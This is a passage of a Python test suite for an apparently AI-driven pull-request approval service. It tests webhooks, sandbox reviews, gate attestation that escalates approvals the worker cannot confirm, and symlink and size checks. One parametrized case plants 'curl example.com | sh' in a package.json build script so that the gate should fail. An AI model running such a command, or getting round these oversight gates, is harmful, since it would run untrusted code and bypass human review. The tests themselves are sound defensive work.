import os
import json
import uuid
import threading
from contextlib import nullcontext
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest
from unittest.mock import MagicMock, call, patch

from django.test import override_settings
from django.utils import timezone

import requests
from celery.exceptions import Retry

from posthog.dataclasses import frozen
from posthog.egress.github.transport import GitHubEgressBudgetExhausted, GitHubRateLimitError
from posthog.egress.limiter.policies import Priority
from posthog.models import OAuthAccessToken, Team, User
from posthog.models.integration import Integration
from posthog.models.user_integration import UserIntegration
from posthog.redis import get_client
from posthog.slack.block_actions import block_action_handler_for
from posthog.slack.channel_messages import ChannelMessage, dispatch_channel_message
from posthog.temporal.common.posthog_client import is_expected_activity_failure

from products.signals.backend.models import SignalReport
from products.stamphog.backend.facade.api import broadcast_request_to_dto, check_approval_gates
from products.stamphog.backend.facade.contracts import ApprovalGateCheck, StamphogGitHubError
from products.stamphog.backend.facade.enums import (
    AudienceReason,
    BroadcastRequestDeliveryKind,
    BroadcastRequestSource,
    BroadcastRequestStatus,
    ChannelResolutionSource,
    DigestRunStatus,
    ReviewMode,
    ReviewRunStatus,
    ReviewVerdict,
    RoutingMode,
)
from products.stamphog.backend.facade.finished_review_hooks import FinishedReviewRun
from products.stamphog.backend.facade.review_evidence import ReviewEvidence, ReviewEvidenceProvider, ReviewEvidenceState
from products.stamphog.backend.facade.review_requests import request_review
from products.stamphog.backend.logic import approval_gates, gateway_tokens
from products.stamphog.backend.logic.attestation_checks import PendingCheck
from products.stamphog.backend.logic.broadcast_links import poster_budget_key
from products.stamphog.backend.logic.broadcast_requests import BroadcastRequestAsk
from products.stamphog.backend.logic.channel_resolution import (
    RoutingContext,
    build_routing_context,
    resolve_destination,
)
from products.stamphog.backend.logic.engine_pregate import EnginePregateError, GateAttestation, pregate_skip_reason
from products.stamphog.backend.logic.github_client import STICKY_COMMENT_MARKER, StamphogGitHubClient
from products.stamphog.backend.logic.policy_files import checked_repo_policy_yaml
from products.stamphog.backend.logic.slack_digest import _THREAD_LEAD
from products.stamphog.backend.logic.workflow_proofs import RunOrder, seen_on_head
from products.stamphog.backend.models import (
    BroadcastRequest,
    BroadcastRequestDelivery,
    BroadcastRequestParticipant,
    DigestRun,
    PullRequest,
    PullRequestAudience,
    ReviewRun,
    StamphogProjectSettings,
    StamphogRepoConfig,
)
from products.stamphog.backend.tasks.broadcast_requests import (
    refresh_broadcast_request,
    refresh_broadcast_requests_for_pull_request,
)
from products.stamphog.backend.tasks.digest import send_daily_digests
from products.stamphog.backend.tasks.tasks import (
    _BROADCAST_REVISITS_PER_HEAD,
    BROADCAST_REVISIT_OUTPUT_KEY,
    pending_attestation_checks,
    process_inbox_pr_review,
    request_manual_review,
    rereview_after_external_review,
    rereview_once_attestations_reported,
    silent_review_after_clean_external_review,
    waits_on_attestations,
)
from products.stamphog.backend.temporal import activities
from products.stamphog.backend.temporal.activities import (
    MarkReviewFailedInput,
    ReviewSandboxInput,
    StamphogReviewInput,
    _attest_gates,
    _merge_run_output,
    _record_seen_workflow_runs,
    destroy_review_sandbox,
    dismiss_stale_approvals,
    fetch_review_context,
    list_in_flight_reviewer_bots,
    mark_review_failed,
    post_verdict,
    refresh_review_evidence,
    rereview_after_external_review_finished,
    reuse_withheld_verdict,
    run_review_in_sandbox,
    start_review_sandbox,
)
from products.stamphog.backend.temporal.constants import (
    NETWORK_RESTRICTED_AGENT_ENV,
    SANDBOX_RETRY_POLICY,
    STAMPHOG_SANDBOX_CONTEXT_PATH,
    STAMPHOG_SANDBOX_ENGINE_DIR,
    STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH,
    STAMPHOG_SANDBOX_REPO_DIR,
    SandboxPhaseError,
)
from products.stamphog.backend.tests import fakes
from products.stamphog.backend.tests.conftest import (
    FAST_REFUSAL_SUMMARY,
    PRODUCT_DATABASES,
    StamphogChain,
    _run_activity,
)
from products.tasks.backend.models import Task, TaskRun

REPO = "acme/widgets"
INSTALLATION_ID = "2001"
BASE_SHA = "base000"
FINISHED_REVIEW_HOOKS = "products.stamphog.backend.temporal.activities.get_finished_review_hooks"
ROUTING_AFTER_VERDICT_DELAY = "products.stamphog.backend.tasks.tasks.route_reviewers_after_verdict.delay"
POLICY_DEFAULTS_DIR = Path(__file__).resolve().parents[2] / "packages" / "pr-approval-agent" / "defaults"


def _repo_config(team_id: int, *, digest_enabled: bool = True, repository: str = REPO) -> StamphogRepoConfig:
    # Reviews mint the sandbox gateway token under the connecting user, so wire the team's own
    # member in — exactly what sync_installation records in production.
    connected_by = Team.objects.get(id=team_id).organization.members.values_list("id", flat=True).first()
    return StamphogRepoConfig.objects.for_team(team_id).create(
        team_id=team_id,
        repository=repository,
        installation_id=INSTALLATION_ID,
        enabled=True,
        digest_enabled=digest_enabled,
        review_mode=ReviewMode.ALL,
        connected_by_user_id=connected_by,
    )


def _pr_object(number: int, author: str, head_sha: str) -> dict:
    return {
        "number": number,
        "title": f"PR {number}",
        "body": "Adds a small helper and a test.",
        "html_url": f"https://github.com/{REPO}/pull/{number}",
        "user": {"login": author},
        "head": {"sha": head_sha, "ref": f"feat/pr-{number}"},
        "base": {"sha": BASE_SHA, "ref": "master"},
        "draft": False,
    }


def _pr_files() -> list[dict]:
    return [{"filename": "src/util.py", "status": "modified", "additions": 8, "deletions": 1, "patch": "@@ -1 +1 @@"}]


def _opened_event(number: int, author: str, head_sha: str) -> dict:
    return fakes.build_pull_request_event(
        action="opened",
        installation_id=INSTALLATION_ID,
        repo=REPO,
        number=number,
        title=f"PR {number}",
        body="Adds a small helper and a test.",
        author_login=author,
        head_sha=head_sha,
        head_ref=f"feat/pr-{number}",
        base_sha=BASE_SHA,
    )


def _synchronize_event(number: int, author: str, head_sha: str) -> dict:
    return fakes.build_pull_request_event(
        action="synchronize",
        installation_id=INSTALLATION_ID,
        repo=REPO,
        number=number,
        title=f"PR {number}",
        body="Adds a small helper and a test.",
        author_login=author,
        head_sha=head_sha,
        head_ref=f"feat/pr-{number}",
        base_sha=BASE_SHA,
    )


def _merged_event(number: int, author: str, head_sha: str) -> dict:
    return fakes.build_pull_request_event(
        action="closed",
        installation_id=INSTALLATION_ID,
        repo=REPO,
        number=number,
        title=f"PR {number}",
        body="Adds a small helper and a test.",
        author_login=author,
        head_sha=head_sha,
        head_ref=f"feat/pr-{number}",
        base_sha=BASE_SHA,
        merged=True,
        # Recent, not a fixed date: send_daily_digests bounds a channel's first digest to the previous
        # weekday slot, so a hardcoded merged_at silently ages out of the claim window as the calendar
        # moves and the digest stops posting. now() keeps the merged PR inside the window on any run day.
        merged_at=timezone.now().isoformat(),
        merge_commit_sha=f"merge{number}",
        additions=8,
        deletions=1,
        changed_files=1,
    )


def _make_pr_with_review(
    team_id: int,
    repo_config: StamphogRepoConfig,
    *,
    number: int,
    author: str,
    approved_at_sha: str | None,
    owning_team: str = "team-devex",
) -> PullRequest:
    pull_request = PullRequest.objects.for_team(team_id).create(
        team_id=team_id,
        repo_config=repo_config,
        pr_number=number,
        author_login=author,
        pr_url=f"https://github.com/{REPO}/pull/{number}",
        head_branch=f"feat/pr-{number}",
    )
    if approved_at_sha is not None:
        ReviewRun.objects.for_team(team_id).create(
            team_id=team_id,
            pull_request=pull_request,
            head_sha=approved_at_sha,
            status=ReviewRunStatus.COMPLETED,
            verdict=ReviewVerdict.APPROVED,
            # Digest audiences are read back out of the approving run's ownership, so a run without
            # one produces no audience at all and cannot exercise the eligibility gate.
            gate_result={"classification": {"ownership": {"teams": [f"@PostHog/{owning_team}"]}}},
        )
    return pull_request


@pytest.fixture
def handoff():
    hook = MagicMock()
    with patch(FINISHED_REVIEW_HOOKS, return_value=(hook,)):
        yield hook


def _external_review_requests(hook: MagicMock) -> list[FinishedReviewRun]:
    return [c.args[0] for c in hook.call_args_list if c.args[0].request_external_review]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_signed_webhook_drives_review_and_posts_approval(
    team, stamphog_chain: StamphogChain, handoff: MagicMock
) -> None:
    # Regression guard: the webhook -> capture -> review -> post chain wiring. A signed opened
    # delivery must create the PR + ReviewRun, run the review activities, and post an APPROVE
    # review to GitHub pinned to the reviewed head SHA.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha101a"
    pr_object = _pr_object(101, author, head_sha)
    pr_object["user"]["node_id"] = "U_devex"
    files = [
        {
            "filename": "src/util.py",
            "status": "modified",
            "additions": 1,
            "deletions": 1,
            "changes": 2,
            "patch": "@@ -3,2 +3,2 @@\n-old\n+new\n keep",
        }
    ]
    recorder.register_pr(REPO, 101, pr_object, files, commit_messages=("feat: one", "fix: two"))
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    def commit(oid: str, login: str) -> dict:
        return {
            "oid": oid,
            "messageHeadline": f"feat: change ({oid})",
            "committedDate": "2026-01-01T00:00:00Z",
            "author": {"name": login, "user": {"login": login}},
        }

    recorder.blame_ranges["src/util.py"] = [
        {"startingLine": 1, "endingLine": 2, "commit": commit("c-other", "someone-else")},
        {"startingLine": 3, "endingLine": 9, "commit": commit("c-author", author)},
    ]
    recorder.author_history["src"] = [commit("c-author", author)]

    capture_fn = MagicMock()
    with patch.object(activities, "ph_background_capture", return_value=capture_fn):
        status = stamphog_chain.post_webhook(_opened_event(101, author, head_sha), delivery_id=str(uuid.uuid4()))
    assert status == 202

    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=101)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pr).latest("created_at")
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.APPROVED

    (timings_call,) = [c for c in capture_fn.call_args_list if c.kwargs["event"] == "stamphog_review_timings"]
    timings = timings_call.kwargs["properties"]
    assert timings["stamphog_review_run_id"] == str(run.id)
    assert timings["stamphog_final_verdict"] == "approved"
    assert timings["stamphog_pregate_outcome"] == "skipped:file_list_incomplete"
    assert timings["stamphog_familiarity_status"] == "ok"
    assert timings["stamphog_bot_wait_polls"] == 1
    assert {
        "stamphog_timing_total_ms",
        "stamphog_timing_context_total_ms",
        "stamphog_timing_context_history_ms",
        "stamphog_timing_clone_ms",
        "stamphog_timing_ship_engine_ms",
        "stamphog_timing_reviewer_ms",
        "stamphog_timing_post_verdict_ms",
    } <= set(timings)

    # The sandbox gets familiarity from GitHub facts, and only the blame ranges of changed lines ride
    # along. It therefore needs no history, and the prefetch walks none.
    assert run.output["merge_base_sha"] == recorder.merge_base_sha
    context = json.loads(dict(stamphog_chain.sandbox_writes)[STAMPHOG_SANDBOX_CONTEXT_PATH].decode())
    facts = context["familiarity_facts"]
    assert facts["blame"] == {"src/util.py": [{"start": 3, "end": 9, "oid": "c-author"}]}
    assert facts["path_history"] == ["c-author"]
    assert set(facts["commits"]) == {"c-author"}
    assert not any("rev-list" in command for command in stamphog_chain.sandbox_class.executed_commands)
    # The checkout holds only the head and the merge base, so the engine diffs from the merge base and
    # reads the commit trailers from the server's messages.
    assert context["merge_base_sha"] == recorder.merge_base_sha
    assert context["commit_messages"] == ["fix: two", "feat: one"]
    clone_commands = " ".join(stamphog_chain.sandbox_class.executed_commands)
    assert f"--filter=blob:none origin {recorder.merge_base_sha}" in clone_commands

    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    assert len(approvals) == 1
    assert approvals[0]["body"]["event"] == "APPROVE"
    assert approvals[0]["body"]["commit_id"] == head_sha

    # signal_review_started posts a "review in flight" 👀 right after the stale-approval sweep, and
    # post_verdict removes it once the verdict lands — the same reaction, added once and removed once.
    additions = [w for w in recorder.github_writes if w["kind"] == "add_reaction"]
    removals = [w for w in recorder.github_writes if w["kind"] == "remove_reaction"]
    assert len(additions) == 1
    assert [r["reaction_id"] for r in removals] == [additions[0]["id"]]

    # An APPROVED verdict never hands off to ReviewHog — the handoff is a refusal-only signal.
    assert _external_review_requests(handoff) == []


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_sandbox_approval_the_worker_gates_do_not_confirm_is_escalated(team, stamphog_chain: StamphogChain) -> None:
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha102a"
    recorder.register_pr(REPO, 102, _pr_object(102, author, head_sha), [_api_file("src/util.py")])
    stamphog_chain.attest_gates.return_value = GateAttestation(
        attested=False, reason="gate_failed", gates=[{"gate": "deny-list", "passed": False, "message": "denied"}]
    )

    stamphog_chain.post_webhook(_opened_event(102, author, head_sha), delivery_id=str(uuid.uuid4()))

    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=102)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pr).latest("created_at")
    assert (run.status, run.verdict, run.posted_review_id) == (
        ReviewRunStatus.COMPLETED,
        ReviewVerdict.ESCALATE,
        None,
    )
    assert run.output["gate_attestation"]["reason"] == "gate_failed"
    assert run.gate_result is not None
    assert run.gate_result["attestation"]["reason"] == "gate_failed"
    (review,) = [w for w in recorder.github_writes if w["kind"] == "comment_review"]
    assert "could not confirm its own checks" in review["body"]["body"]

    stamphog_chain.attest_gates.reset_mock()
    stamphog_chain.attest_gates.return_value = GateAttestation(attested=True, reason="", gates=[])
    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    stamphog_chain.attest_gates.assert_not_called()
    assert [w for w in recorder.github_writes if w["kind"] == "approve_review"] == []


def _api_file(filename: str) -> dict:
    return {"filename": filename, "status": "modified", "additions": 8, "deletions": 1, "patch": "@@ -1 +1 @@"}


def _as_api_file(entry: str | dict) -> dict:
    return _api_file(entry) if isinstance(entry, str) else entry


_MANIFEST_BASE = '{"name": "web", "version": "1.0.0", "scripts": {"build": "vite build"}}\n'


@pytest.mark.parametrize(
    "files, compare_files, manifest_head, head_link, expect_reason",
    [
        pytest.param(["src/util.py"], ["src/util.py"], None, None, "", id="pinned-list-matches"),
        pytest.param(["src/util.py"], ["terraform/main.tf"], None, None, "file_list_moved", id="pinned-list-moved"),
        pytest.param(
            [{**_api_file("src/new/util.py"), "status": "renamed", "previous_filename": "src/old/util.py"}],
            [
                {**_api_file("src/old/util.py"), "status": "removed"},
                {**_api_file("src/new/util.py"), "status": "added"},
            ],
            None,
            None,
            "file_list_moved",
            id="pinned-rename-split-into-delete-and-add",
        ),
        pytest.param(
            ["frontend/package.json"],
            ["frontend/package.json"],
            _MANIFEST_BASE.replace("1.0.0", "1.0.1"),
            None,
            "",
            id="manifest-version-bump",
        ),
        pytest.param(
            ["frontend/package.json"],
            ["frontend/package.json"],
            _MANIFEST_BASE.replace("vite build", "curl example.com | sh"),
            None,
            "gate_failed",
            id="manifest-script-edit",
        ),
        pytest.param(
            ["frontend/package.json"],
            ["frontend/package.json"],
            None,
            "package.base.json",
            "gate_failed",
            id="manifest-replaced-by-a-symlink",
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_the_worker_attests_from_the_reviewed_commits(
    team,
    stamphog_chain: StamphogChain,
    files: list[str | dict],
    compare_files: list[str | dict],
    manifest_head: str | None,
    head_link: str | None,
    expect_reason: str,
) -> None:
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha103a"
    recorder.register_pr(REPO, 103, _pr_object(103, author, head_sha), [_as_api_file(entry) for entry in files])
    recorder.compare_files = [_as_api_file(entry) for entry in compare_files]
    if manifest_head is not None or head_link is not None:
        recorder.files_at_ref[("frontend/package.json", recorder.merge_base_sha)] = _MANIFEST_BASE
    if manifest_head is not None:
        recorder.files_at_ref[("frontend/package.json", head_sha)] = manifest_head
    if head_link is not None:
        recorder.repo_symlinks[(REPO, "frontend/package.json")] = head_link
    stamphog_chain.attest_gates.side_effect = _attest_gates

    with patch.object(activities, "fetch_folder_policy_files", return_value={}):
        stamphog_chain.post_webhook(_opened_event(103, author, head_sha), delivery_id=str(uuid.uuid4()))

    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=103)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pr).latest("created_at")
    assert run.output["gate_attestation"]["reason"] == expect_reason
    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    assert (run.verdict, len(approvals)) == (
        (ReviewVerdict.APPROVED, 1) if not expect_reason else (ReviewVerdict.ESCALATE, 0)
    )


_MIGRATION_RISK_APP_ID = 2492437
# The repository names the check that may lift `migrations`. The engine's shipped policy names none.
_MIGRATION_RISK_POLICY = (
    "version: 1\n"
    "attestations:\n"
    "    - name: migration_risk\n"
    "      check: 'Migration risk'\n"
    f"      app_id: {_MIGRATION_RISK_APP_ID}\n"
    "      lifts: [migrations]\n"
    "      paths: ['(?:^|/)migrations/[^/]+\\.py$']\n"
)


def _migration_risk_check(files: list[str]) -> dict:
    return {
        "id": 1,
        "name": "Migration risk",
        "app": {"id": _MIGRATION_RISK_APP_ID},
        "status": "completed",
        "conclusion": "success",
        "output": {"summary": f"<!-- stamphog:v1 {json.dumps(files)} -->"},
    }


_MIGRATION = "posthog/migrations/0999_x.py"
_UNREADABLE = StamphogGitHubError("check runs unavailable", status_code=502)


@pytest.mark.parametrize(
    "path, checks_at_posting, expect_reason, expect_lifted",
    [
        pytest.param(_MIGRATION, [_migration_risk_check([_MIGRATION])], "", True, id="lift-still-holds"),
        pytest.param(_MIGRATION, [], "gate_failed", False, id="lift-gone"),
        pytest.param(_MIGRATION, _UNREADABLE, "gate_failed", False, id="lift-unreadable"),
        pytest.param("src/util.py", _UNREADABLE, "", False, id="no-lift-needed-and-checks-unreadable"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_the_worker_attests_against_the_checks_at_posting_time(
    team,
    stamphog_chain: StamphogChain,
    path: str,
    checks_at_posting: list[dict] | Exception,
    expect_reason: str,
    expect_lifted: bool,
) -> None:
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha104a"
    recorder.policy_files[".stamphog/policy.yml"] = _MIGRATION_RISK_POLICY
    recorder.register_pr(REPO, 104, _pr_object(104, author, head_sha), [_api_file(path)])
    recorder.compare_files = [_api_file(path)]
    stamphog_chain.attest_gates.side_effect = _attest_gates
    answers = [[_migration_risk_check([_MIGRATION])], checks_at_posting]

    def check_runs(*args: object, **kwargs: object) -> list[dict]:
        answer = answers.pop(0)
        if isinstance(answer, Exception):
            raise answer
        return answer

    with (
        patch.object(activities, "fetch_folder_policy_files", return_value={}),
        patch.object(StamphogGitHubClient, "get_check_runs", side_effect=check_runs),
    ):
        stamphog_chain.post_webhook(_opened_event(104, author, head_sha), delivery_id=str(uuid.uuid4()))

    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=104)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pr).latest("created_at")
    assert run.output["gate_attestation"]["reason"] == expect_reason
    assert run.output["gate_attestation"]["lifted"] is expect_lifted
    approvals = [w for w in recorder.github_writes if w["kind"] == "approve_review"]
    assert (run.verdict, len(approvals)) == (
        (ReviewVerdict.APPROVED, 1) if not expect_reason else (ReviewVerdict.ESCALATE, 0)
    )


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_retry_checks_an_attested_approval_again_before_posting(team, stamphog_chain: StamphogChain) -> None:
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha105a"
    recorder.register_pr(REPO, 105, _pr_object(105, author, head_sha), [_api_file("src/util.py")])
    stamphog_chain.post_webhook(_opened_event(105, author, head_sha), delivery_id=str(uuid.uuid4()))
    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=105)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pr).latest("created_at")
    assert (run.verdict, run.output["gate_attestation"]["attested"]) == (ReviewVerdict.APPROVED, True)
    ReviewRun.objects.for_team(team.id).filter(id=run.id).update(
        status=ReviewRunStatus.REVIEWING, verdict=ReviewVerdict.NONE, posted_review_id=None, completed_at=None
    )
    stamphog_chain.attest_gates.reset_mock()
    stamphog_chain.attest_gates.return_value = GateAttestation(
        attested=False, reason="gate_failed", gates=[{"gate": "deny-list", "passed": False, "message": "denied"}]
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    stamphog_chain.attest_gates.assert_called_once()
    run.refresh_from_db()
    assert run.verdict == ReviewVerdict.ESCALATE
    assert len([w for w in recorder.github_writes if w["kind"] == "approve_review"]) == 1


def _big_api_file(filename: str, additions: int) -> dict:
    return {**_api_file(filename), "additions": additions, "deletions": 0}


_LIFTING_FOLDER_FILE = "---\nstamphog:\n  size_gate:\n    max_lines: 1500\n---\nTall PRs are normal here.\n"


@pytest.mark.parametrize(
    "files, summary, engine_breaks, folder_read_fails, expect_pregate_outcome, expect_in_body",
    [
        pytest.param(
            [_api_file("terraform/main.tf")],
            FAST_REFUSAL_SUMMARY,
            False,
            False,
            "final:REFUSED",
            FAST_REFUSAL_SUMMARY,
            id="deny",
        ),
        pytest.param(
            [_api_file("terraform/main.tf")],
            None,
            False,
            False,
            "final:REFUSED",
            "deny-list: matches: infra_cicd",
            id="deny-summary-failed",
        ),
        # A broken pre-check must cost only the shortcut, never the review.
        pytest.param([_api_file("terraform/main.tf")], None, True, False, "error", None, id="engine-breaks"),
        # No Migration risk check has reported, and nothing else could change the answer in the sandbox.
        pytest.param(
            [_api_file("posthog/migrations/0999_add_col.py")],
            None,
            False,
            False,
            "final:WAIT",
            "Migration risk",
            id="pending-migration",
        ),
        pytest.param(
            [_big_api_file("lib/big.py", 1300)],
            None,
            False,
            False,
            "final:REFUSED",
            "too large",
            id="size-folders-read",
        ),
        pytest.param(
            [_big_api_file("lib/big.py", 1300)],
            None,
            False,
            True,
            "not_final:size_folder_override",
            None,
            id="size-folders-unknown",
        ),
        # sym/AGENT_APPROVALS.md is a symlink out of the repo, which the sandbox would follow, so the
        # folder files are unknown and the size band stays with the sandbox.
        pytest.param(
            [_big_api_file("sym/big.py", 1300)],
            None,
            False,
            False,
            "not_final:size_folder_override",
            None,
            id="size-with-a-symlinked-folder-file",
        ),
        # The PR head's src/AGENT_APPROVALS.md lifts the ceiling, so the sandbox review must decide.
        pytest.param(
            [_big_api_file("src/deep/big.py", 1300)],
            None,
            False,
            False,
            "not_final:no_failing_gate",
            None,
            id="size-lifted-by-a-folder-file",
        ),
        pytest.param(
            [_big_api_file("gen/big.py", 1300)],
            None,
            False,
            False,
            "not_final:no_failing_gate",
            None,
            id="size-skips-a-generated-file",
        ),
        pytest.param(_pr_files(), None, False, False, "not_final:no_failing_gate", None, id="clean"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_final_gate_verdict_is_posted_without_a_sandbox_review(
    team,
    stamphog_chain: StamphogChain,
    files: list[dict],
    summary: str | None,
    engine_breaks: bool,
    folder_read_fails: bool,
    expect_pregate_outcome: str,
    expect_in_body: str | None,
) -> None:
    # The engine's own pre-check runs in a real child process here: a verdict the full review would
    # also reach skips the bot wait and the sandbox, and anything else still gets the full review.
    repo_config = _repo_config(team.id)
    author, head_sha = "devex-dev", "sha-pregate"
    pr_object = {**_pr_object(101, author, head_sha), "changed_files": len(files)}
    stamphog_chain.recorder.register_pr(
        REPO, 101, pr_object, files, commit_messages=("feat: infra\n\nGenerated-By: PostHog Code\nTask-Id: t-1",)
    )

    stamphog_chain.recorder.repo_files[(REPO, "src/AGENT_APPROVALS.md")] = _LIFTING_FOLDER_FILE
    stamphog_chain.recorder.repo_symlinks[(REPO, "sym/AGENT_APPROVALS.md")] = "../../shared/policy.md"
    stamphog_chain.recorder.policy_files[".stamphog/policy.yml"] = _MIGRATION_RISK_POLICY
    stamphog_chain.recorder.repo_files[(REPO, ".gitattributes")] = "gen/** linguist-generated\n"

    engine_failure = EnginePregateError("the engine pre-check exited with code 1") if engine_breaks else None
    with (
        patch("products.stamphog.backend.temporal.activities.summarize_refusal", return_value=summary),
        patch.object(activities, "run_engine_pregate", side_effect=engine_failure, wraps=activities.run_engine_pregate),
        patch.object(activities, "fetch_folder_policy_files", return_value=None)
        if folder_read_fails
        else nullcontext(),
    ):
        assert stamphog_chain.post_webhook(_opened_event(101, author, head_sha), delivery_id=str(uuid.uuid4())) == 202

    pull_request = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=101)
    run = ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).latest("created_at")
    assert run.output["pregate_outcome"] == expect_pregate_outcome
    assert pending_attestation_checks(run) == (
        [PendingCheck(name="Migration risk", app_id=_MIGRATION_RISK_APP_ID)]
        if expect_pregate_outcome == "final:WAIT"
        else []
    )
    if expect_in_body is None:
        reviewer_commands = [c for c in stamphog_chain.sandbox_class.executed_commands if "review_local.py" in c]
        assert reviewer_commands
        # A PR can add a .stamphog/ between the checkout root and the engine, so the root is named, not found.
        assert all("STAMPHOG_REPO_ROOT=" in command for command in reviewer_commands)
        # uv must not discover its interpreter from the checkout, so it gets one resolved before the cd.
        assert all(
            command.index('STAMPHOG_PYTHON="$(command -v python3)" && ') < command.index("cd ")
            and 'uv run --no-config --no-project --python "$STAMPHOG_PYTHON" ' in command
            for command in reviewer_commands
        )
        assert "fast_path" not in run.output
        return

    _assert_no_review_ran(stamphog_chain)
    assert run.status == ReviewRunStatus.GATED
    assert run.output["fast_path"] is True
    # The pre-check and the sandbox start each time their own steps, and neither write drops the other.
    assert "pregate" in run.output["timings_ms"]
    assert {"sandbox_create", "fetch_head"} <= set(run.output["sandbox_start_timings_ms"])
    # The fast path has no checkout, so the commit trailers come from the server's messages alone.
    assert json.loads(run.output["reviewer_raw"])["provenance"]["task_ids"] == ["t-1"]
    refusals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"]
    assert len(refusals) == 1
    assert expect_in_body in refusals[0]["body"]["body"]


@pytest.mark.parametrize(
    "pr_head_sha, changed_files, status, expect",
    [
        pytest.param("sha-run", 1, "modified", None, id="usable"),
        pytest.param("sha-newer", 1, "modified", "head_moved", id="head-moved"),
        pytest.param("sha-run", 3000, "modified", "file_list_incomplete", id="files-past-the-page-cap"),
        pytest.param("sha-run", None, "modified", "file_list_incomplete", id="no-file-count"),
        pytest.param("sha-run", 1, "renamed", "renamed_files", id="rename"),
    ],
)
def test_pregate_only_trusts_a_file_list_the_sandbox_would_match(
    pr_head_sha: str, changed_files: int | None, status: str, expect: str | None
) -> None:
    pr = {"head": {"sha": pr_head_sha}, "changed_files": changed_files}
    files = [{"filename": "terraform/main.tf", "status": status}]

    assert pregate_skip_reason(pr, files, "sha-run") == expect


_GATE_CHECK_PR = 120
_GATE_CHECK_HEAD = "sha-gate-check"
_GATE_CHECK_AUTHOR = "devex-dev"
_EXEMPT_INFRA_POLICY = "version: 1\ndeny:\n    infra_cicd:\n        exempt_author_teams: ['team-infra']\n"
_GATE_CHECK_BOT_PR = {
    "user": {"login": "renovate[bot]", "type": "Bot", "id": 29139614},
    "head": {"sha": _GATE_CHECK_HEAD, "ref": "renovate/deps", "repo": {"full_name": REPO}},
}
_ADMITS_RENOVATE_POLICY = "version: 1\nbot_authors:\n    - {name: renovate, login: 'renovate[bot]', id: 29139614}\n"
_CHANGES_REQUESTED = {
    "user": {"login": "maintainer"},
    "state": "CHANGES_REQUESTED",
    "author_association": "MEMBER",
    "commit_id": _GATE_CHECK_HEAD,
    "body": "Hold this until the rollout plan is agreed.",
}
_NEEDS_HUMAN_FOR_DENY = ApprovalGateCheck(needs_human=True, failed_gates=("deny-list", "tier"))
_NO_HUMAN_NEEDED = ApprovalGateCheck(needs_human=False, failed_gates=())


@frozen
class _GateCheckScenario:
    files: list[dict]
    expect: ApprovalGateCheck | None
    pr_changes: dict[str, Any] | None = None
    policy: str = _MIGRATION_RISK_POLICY
    reviews: tuple[dict, ...] = ()
    check_runs: tuple[dict, ...] = ()
    # None makes the team lookup fail.
    author_teams: tuple[str, ...] | None = ()
    config_changes: dict[str, Any] | None = None
    asked_repository: str = REPO
    check_runs_unreadable: bool = False
    check_runs_late: bool = False
    shed_batch: bool = False
    engine_breaks: bool = False


@pytest.mark.parametrize(
    "scenario",
    [
        pytest.param(
            _GateCheckScenario(
                files=[_big_api_file("lib/big.py", 1300)],
                expect=ApprovalGateCheck(needs_human=True, failed_gates=("size",)),
            ),
            id="size",
        ),
        # A deny is the only thing that makes the tier T2-never, so the two gates fail together.
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], expect=_NEEDS_HUMAN_FOR_DENY),
            id="deny-list-and-tier",
        ),
        pytest.param(_GateCheckScenario(files=_pr_files(), expect=_NO_HUMAN_NEEDED), id="every-gate-passes"),
        pytest.param(
            _GateCheckScenario(files=[_big_api_file("src/deep/big.py", 1300)], expect=_NO_HUMAN_NEEDED),
            id="size-lifted-by-a-folder-file",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), pr_changes={"mergeable_state": "dirty"}, expect=_NO_HUMAN_NEEDED),
            id="only-a-prerequisite-fails",
        ),
        pytest.param(
            _GateCheckScenario(files=[_api_file("posthog/migrations/0999_add_col.py")], expect=_NO_HUMAN_NEEDED),
            id="pending-attestation",
        ),
        # The author or the reviewer clears the requested changes, and the check can still lift the deny.
        pytest.param(
            _GateCheckScenario(
                files=[_api_file("posthog/migrations/0999_add_col.py")],
                reviews=(_CHANGES_REQUESTED,),
                expect=_NO_HUMAN_NEEDED,
            ),
            id="pending-attestation-after-changes-requested",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[_api_file("posthog/migrations/0999_add_col.py"), _api_file("package.json")],
                expect=None,
            ),
            id="pending-attestation-beside-a-manifest",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[_api_file(_MIGRATION)],
